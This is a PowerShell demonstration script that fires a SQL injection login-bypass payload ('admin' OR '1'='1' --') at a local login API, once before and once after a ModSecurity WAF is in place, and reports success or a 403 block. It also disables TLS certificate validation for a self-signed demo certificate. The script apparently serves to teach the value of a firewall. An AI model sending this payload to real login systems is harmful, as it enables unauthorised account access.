# =====================================================================
#  Live attack: SQL injection on the login
#   -Target before  -> http://localhost:8080  (insecure: attacker logs in as admin)
#   -Target after   -> https://localhost      (secure: firewall/WAF answers 403)
# =====================================================================
param(
    [ValidateSet('before', 'after', 'both')]
    [string]$Target = 'both'
)

# Accept the self-signed demo certificate
$extra = @{}
if ($PSVersionTable.PSVersion.Major -ge 6) {
    $extra.SkipCertificateCheck = $true
} else {
    [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
    [Net.ServicePointManager]::ServerCertificateValidationCallback = { $true }
}

$payload = "admin' OR '1'='1' --"
$anyPass = 'x'      # the attacker does not know the real password

function Send-Attack([string]$Name, [string]$Url) {
    Write-Host "`n[$Name] POST $Url" -ForegroundColor Cyan
    Write-Host "   username = $payload"
    Write-Host "   password = (anything)"
    $body = @{ username = $payload; password = $anyPass } | ConvertTo-Json -Compress
    try {
        $r = Invoke-WebRequest -Uri $Url -Method Post -Body $body -ContentType 'application/json' -UseBasicParsing -TimeoutSec 10 @extra
        Write-Host "   -> HTTP $([int]$r.StatusCode)  $($r.Content)" -ForegroundColor Red
        Write-Host "   ATTACK SUCCEEDED: logged in without the password!" -ForegroundColor Red
    } catch {
        $resp = $_.Exception.Response
        if ($null -eq $resp) {
            Write-Host "   -> no answer ($($_.Exception.Message)). Is this stack running?" -ForegroundColor Yellow
            return
        }
        $code = [int]$resp.StatusCode
        if ($code -eq 403) {
            Write-Host "   -> HTTP 403 Forbidden" -ForegroundColor Green
            Write-Host "   ATTACK BLOCKED by the firewall (ModSecurity WAF + OWASP CRS)" -ForegroundColor Green
        } else {
            Write-Host "   -> HTTP $code  (attack did not work)" -ForegroundColor Green
        }
    }
}

if ($Target -in 'before', 'both') { Send-Attack 'BEFORE' 'http://localhost:8080/api/login' }
if ($Target -in 'after', 'both')  { Send-Attack 'AFTER'  'https://localhost/api/login' }
Write-Host ''
